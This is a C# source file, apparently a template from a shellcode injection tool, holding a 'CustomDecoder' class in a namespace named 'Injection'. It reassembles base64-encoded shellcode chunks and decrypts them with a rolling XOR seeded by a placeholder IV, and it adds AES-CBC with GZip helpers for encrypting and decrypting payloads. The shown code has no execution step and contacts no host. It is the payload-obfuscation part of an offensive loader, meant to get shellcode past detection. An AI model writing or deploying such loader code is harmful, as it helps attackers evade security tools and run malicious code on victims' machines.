using System.Collections;
using System.Collections.Generic;
using System;
using System.Linq;
using System.Security.Cryptography;
using System.IO;
using System.IO.Compression;
using System.Text;

namespace Injection {

    class CustomDecoder {
        public static string defaultSeed = "{ivSeed}";

        public static byte[] ParseSeed(string seed)
        {
            return ConvertFromHexString(seed);
        }

        public static byte[] ConvertFromHexString(string hex)
        {
            hex = hex.Replace(" ", "").Replace("0x", "");
            return Enumerable.Range(0, hex.Length / 2)
                             .Select(x => Convert.ToByte(hex.Substring(x * 2, 2), 16))
                             .ToArray();
        }

        public static byte[] StreamDecodePayload(List<string> shellcodeChunks, byte[] ivSeed)
        {
            int totalBytes = 0;
            foreach (string chunk in shellcodeChunks)
            {
                totalBytes += Convert.FromBase64String(chunk).Length;
            }
            byte [] shellcode = new byte[totalBytes];
            int offset = 0;

            foreach (string chunk in shellcodeChunks)
            {
                byte[] chunkBytes = Convert.FromBase64String(chunk);
                Buffer.BlockCopy(chunkBytes, 0, shellcode, offset, chunkBytes.Length);
                offset += chunkBytes.Length;
            }
            return DecryptRollingXORMultiSeed(shellcode, ivSeed);
        }
        public static byte[] DecryptRollingXORMultiSeed<T, U>(T shellcode, U ivSeed)
        {
            Console.WriteLine($"[*] Decrypting payload with generic types T: {typeof(T).Name}, U: {typeof(U).Name}");
            return DecryptRollingXORMultiSeed((dynamic)shellcode, (dynamic)ivSeed);
        }

        public static byte[] DecryptRollingXORMultiSeed(byte[] shellcode, string ivSeed)
        {
            return DecryptRollingXORMultiSeed(shellcode, ParseSeed(ivSeed));
        }
        public static byte[] DecryptRollingXORMultiSeed(List<string> shellcodeChunks, byte[] ivSeed)
        {
            Console.WriteLine($"[*] Decrypting payload with {shellcodeChunks.Count} chunks and IV seed length: {ivSeed.Length} bytes.");
            return DecryptRollingXORMultiSeed(Convert.FromBase64String(string.Join("", shellcodeChunks)), ivSeed);
        }
        public static byte[] DecryptRollingXORMultiSeed(string shellcode, byte[] ivSeed)
        {
            Console.WriteLine($"[*] Decrypting payload with shellcode length: {shellcode.Length} bytes and IV seed length: {ivSeed.Length} bytes.");
            return DecryptRollingXORMultiSeed(Convert.FromBase64String(shellcode), ivSeed);
        }
        public static byte[] DecryptRollingXORMultiSeed(byte[] encryptedShellcode, byte [] ivSeed )
        {
            for (int i = encryptedShellcode.Length - 1; i >= 0; i--)
            {
                if (i >= ivSeed.Length)
                {
                    encryptedShellcode[i] ^= encryptedShellcode[i - ivSeed.Length];
                }
                else
                {
                    encryptedShellcode[i] ^= ivSeed[i];
                }
            }
            return encryptedShellcode;
        }
        public static byte[] CompressAndEncrypt(byte[] plainBytes, string hexKey, string hexIv)
        {
            using (Aes aes = CreateAes(hexKey, hexIv))
            using (MemoryStream outputStream = new MemoryStream())
            {
                using (CryptoStream cryptoStream = new CryptoStream(outputStream, aes.CreateEncryptor(), CryptoStreamMode.Write))
                using (GZipStream gzipStream = new GZipStream(cryptoStream, CompressionMode.Compress))
                {
                    gzipStream.Write(plainBytes, 0, plainBytes.Length);
                }
                return outputStream.ToArray();
            }
        }

        public static byte[] DecryptAndDecompress(byte[] encryptedBytes, string hexKey, string hexIv)
        {
            using (Aes aes = CreateAes(hexKey, hexIv))
            using (MemoryStream inputStream = new MemoryStream(encryptedBytes))
            using (CryptoStream cryptoStream = new CryptoStream(inputStream, aes.CreateDecryptor(), CryptoStreamMode.Read))
            using (GZipStream gzipStream = new GZipStream(cryptoStream, CompressionMode.Decompress))
            using (MemoryStream outputStream = new MemoryStream())
            {
                gzipStream.CopyTo(outputStream);
                return outputStream.ToArray();
            }
        }

        // --- STRING WRAPPERS (UTF-8 & BASE64) ---

        public static string CompressAndEncryptString(string plainText, string hexKey, string hexIv)
        {
            byte[] plainBytes = Encoding.UTF8.GetBytes(plainText);
            byte[] encryptedBytes = CompressAndEncrypt(plainBytes, hexKey, hexIv);
            return Convert.ToBase64String(encryptedBytes);
        }

        public static string DecryptAndDecompressString(string base64Encrypted, string hexKey, string hexIv)
        {
            byte[] encryptedBytes = Convert.FromBase64String(base64Encrypted);
            byte[] plainBytes = DecryptAndDecompress(encryptedBytes, hexKey, hexIv);
            return Encoding.UTF8.GetString(plainBytes);
        }

        private static Aes CreateAes(string hexKey, string hexIv)
        {
            Aes aes = Aes.Create();
            aes.Key = HexStringToBytes(hexKey);
            aes.IV = HexStringToBytes(hexIv);
            aes.Mode = CipherMode.CBC;
            aes.Padding = PaddingMode.PKCS7;
            return aes;
        }

        // --- .NET FRAMEWORK HEX HELPER (Replaces Convert.FromHexString) ---

        private static byte[] HexStringToBytes(string hex)
        {
            int length = hex.Length;
            byte[] bytes = new byte[length / 2];
            for (int i = 0; i < length; i += 2)
            {
                bytes[i / 2] = Convert.ToByte(hex.Substring(i, 2), 16);
            }
            return bytes;
        }
    }
}